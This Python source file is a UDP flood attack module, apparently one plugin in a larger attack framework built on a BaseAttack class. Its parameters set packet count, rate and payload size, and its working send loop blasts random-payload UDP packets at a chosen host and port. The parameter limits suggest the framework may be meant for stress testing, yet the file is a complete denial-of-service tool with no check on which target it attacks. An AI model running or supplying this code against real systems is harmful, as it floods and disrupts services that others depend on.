#!/usr/bin/env python3
"""
UDP Flood Attack Module
Sends UDP packets to overwhelm the target
"""

import time
import random
import socket
import struct
from typing import Dict, Any
from .base_attack import BaseAttack

class UDPFloodAttack(BaseAttack):
    """UDP Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.source_ports = list(range(1024, 65535))
    
    def get_name(self) -> str:
        return "UDP Flood Attack"
    
    def get_description(self) -> str:
        return "Sends UDP packets to overwhelm the target with traffic"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'packet_count': {
                'type': 'int',
                'default': 10000,
                'min': 1000,
                'max': 100000,
                'description': 'Number of UDP packets to send'
            },
            'packet_rate': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 10000,
                'description': 'Packets per second'
            },
            'payload_size': {
                'type': 'int',
                'default': 1024,
                'min': 0,
                'max': 1400,
                'description': 'Payload size in bytes'
            }
        }
    
    def _execute_attack(self) -> None:
        """Execute UDP flood attack"""
        try:
            # Get parameters
            packet_count = self.params.get('packet_count', 10000)
            packet_rate = self.params.get('packet_rate', 1000)
            payload_size = self.params.get('payload_size', 1024)
            
            # Calculate delay between packets
            delay = 1.0 / packet_rate if packet_rate > 0 else 0.001
            
            # Create UDP socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            
            try:
                # Create and send packets
                for i in range(packet_count):
                    if not self.is_running:
                        break
                    
                    # Generate random payload
                    payload = self._generate_payload(payload_size)
                    
                    # Send packet
                    sock.sendto(payload, (self.target['host'], self.target['port']))
                    
                    # Update statistics
                    self._update_stats(packets=1, bytes=len(payload))
                    
                    # Add delay
                    if delay > 0:
                        time.sleep(delay)
                        
            finally:
                sock.close()
                
        except Exception as e:
            self._add_error(f"UDP flood execution error: {str(e)}")
    
    def _generate_payload(self, size: int) -> bytes:
        """Generate random payload data"""
        return bytes(random.getrandbits(8) for _ in range(size))
